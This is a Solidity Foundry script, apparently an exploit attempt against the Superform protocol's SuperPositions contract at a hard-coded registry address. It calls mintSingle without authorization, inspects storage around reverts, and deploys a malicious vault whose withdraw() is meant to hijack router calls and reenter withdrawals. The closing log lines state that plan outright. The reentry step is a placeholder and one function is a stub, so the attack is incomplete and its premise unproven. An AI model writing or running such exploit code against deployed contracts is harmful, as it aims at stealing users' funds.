// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

/**
 * @title MintInterceptor
 * @notice Intercept mint execution to capture state before revert
 * 
 * Strategy:
 * 1. Trigger mint process
 * 2. Catch state/counter during execution
 * 3. Interject before revert
 * 4. Use captured state to reenter
 */
contract MintInterceptor {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public owner;
    address public superPositions;
    
    // Captured state during mint
    uint256 public capturedBalance;
    uint256 public capturedCounter;
    bool public stateCaptured = false;
    bytes public capturedReturnData;
    
    // Reentrancy state
    bool public reentered = false;
    uint256 public reentrantBalance;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    /**
     * @notice Intercept mint using low-level call to catch state
     */
    function interceptMint(uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        
        console.log("=== Intercepting Mint Execution ===");
        
        // Checkpoint 1: Before mint
        uint256 balanceBefore = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        console.log("Balance before:", balanceBefore);
        
        // Use low-level call to intercept execution
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.mintSingle.selector,
            owner,
            owner,
            SUPERFORM_ID,
            amount
        );
        
        console.log("Attempting low-level call to intercept...");
        
        // Low-level call with gas limit to catch state
        (bool success, bytes memory returnData) = superPositions.call{gas: gasleft()}(callData);
        
        // Immediately check state (even if call failed)
        uint256 balanceAfter = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        console.log("Balance after call:", balanceAfter);
        
        if (!success) {
            console.log("Call failed, but checking state...");
            console.logBytes(returnData);
            
            // Check if state changed despite failure
            if (balanceAfter != balanceBefore) {
                console.log("CRITICAL: State changed even though call failed!");
                capturedBalance = balanceAfter;
                stateCaptured = true;
            }
        } else {
            console.log("Call succeeded!");
            capturedBalance = balanceAfter;
            stateCaptured = true;
        }
        
        capturedReturnData = returnData;
    }
    
    /**
     * @notice Use delegatecall to intercept and modify execution
     */
    function interceptWithDelegatecall(uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        
        console.log("=== Using Delegatecall to Intercept ===");
        
        // This is more complex - would need to deploy a contract
        // that uses delegatecall to intercept the mint
        console.log("Delegatecall interception requires custom contract");
    }
    
    /**
     * @notice Check storage directly during execution
     */
    function checkStorageDuringMint(uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        
        console.log("=== Checking Storage During Mint ===");
        
        // Calculate storage slot for balance
        // ERC1155 balance mapping: balances[account][id]
        bytes32 slot = keccak256(abi.encodePacked(
            keccak256(abi.encodePacked(owner, uint256(0))),
            SUPERFORM_ID
        ));
        
        uint256 balanceBefore;
        assembly {
            balanceBefore := sload(slot)
        }
        console.log("Storage balance before:", balanceBefore);
        
        // Attempt mint
        try ISuperPositions(superPositions).mintSingle(
            owner,
            owner,
            SUPERFORM_ID,
            amount
        ) {
            uint256 balanceAfter;
            assembly {
                balanceAfter := sload(slot)
            }
            console.log("Storage balance after (success):", balanceAfter);
        } catch {
            // Check storage even after revert
            uint256 balanceAfter;
            assembly {
                balanceAfter := sload(slot)
            }
            console.log("Storage balance after (revert):", balanceAfter);
            
            if (balanceAfter != balanceBefore) {
                console.log("CRITICAL: Storage changed despite revert!");
                capturedBalance = balanceAfter;
                stateCaptured = true;
            }
        }
    }
}

/**
 * @title VaultWithMintInterception
 * @notice Vault that intercepts mint during withdrawal call
 */
contract VaultWithMintInterception {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public owner;
    address public superPositions;
    MintInterceptor public interceptor;
    
    // State captured during mint
    uint256 public mintStateCounter;
    uint256 public mintStateBalance;
    bool public mintStateCaptured = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        interceptor = new MintInterceptor();
    }
    
    /**
     * @notice Called by router - intercepts mint and captures state
     */
    function withdraw(uint256 amount) external returns (uint256) {
        console.log("=== Vault withdraw() - Intercepting Mint ===");
        console.log("Caller:", msg.sender);
        
        // Checkpoint: Before mint
        uint256 balanceBefore = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        console.log("Balance before intercept:", balanceBefore);
        
        // Use interceptor to catch state during mint
        // The interceptor will attempt mint and capture state
        interceptor.interceptMint(amount);
        
        // Check if state was captured
        if (interceptor.stateCaptured()) {
            mintStateCaptured = true;
            mintStateBalance = interceptor.capturedBalance();
            console.log("State captured! Balance:", mintStateBalance);
            
            // If we captured state, we might be able to use it
            // Check if balance changed
            uint256 currentBalance = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            console.log("Current balance:", currentBalance);
            
            if (currentBalance > balanceBefore) {
                console.log("SUCCESS: We have SuperPositions!");
                console.log("Can now reenter withdrawal");
                
                // Reenter withdrawal using captured state
                // ... reentry logic ...
            }
        }
        
        // Also check storage directly
        interceptor.checkStorageDuringMint(amount);
        
        return amount;
    }
    
    receive() external payable {}
}

/**
 * @title TestMintInterception
 * @notice Test intercepting mint execution
 */
contract TestMintInterception is Script {
    function run() external {
        console.log("=== Testing Mint Interception ===");
        
        // Deploy interceptor
        MintInterceptor interceptor = new MintInterceptor();
        console.log("Interceptor deployed:", address(interceptor));
        
        // Test intercepting mint
        console.log("\n=== Test 1: Intercept Mint ===");
        interceptor.interceptMint(1e18);
        
        if (interceptor.stateCaptured()) {
            console.log("State captured successfully!");
            console.log("Captured balance:", interceptor.capturedBalance());
        } else {
            console.log("No state captured");
        }
        
        // Test storage check
        console.log("\n=== Test 2: Check Storage During Mint ===");
        interceptor.checkStorageDuringMint(1e18);
        
        // Deploy vault with interception
        console.log("\n=== Test 3: Vault with Interception ===");
        VaultWithMintInterception vault = new VaultWithMintInterception();
        console.log("Vault deployed:", address(vault));
        console.log("Vault interceptor:", address(vault.interceptor()));
        
        console.log("\n=== Next Steps ===");
        console.log("1. Call withdrawal with vault address");
        console.log("2. Vault will intercept mint execution");
        console.log("3. Capture state before revert");
        console.log("4. Use captured state to reenter");
    }
}






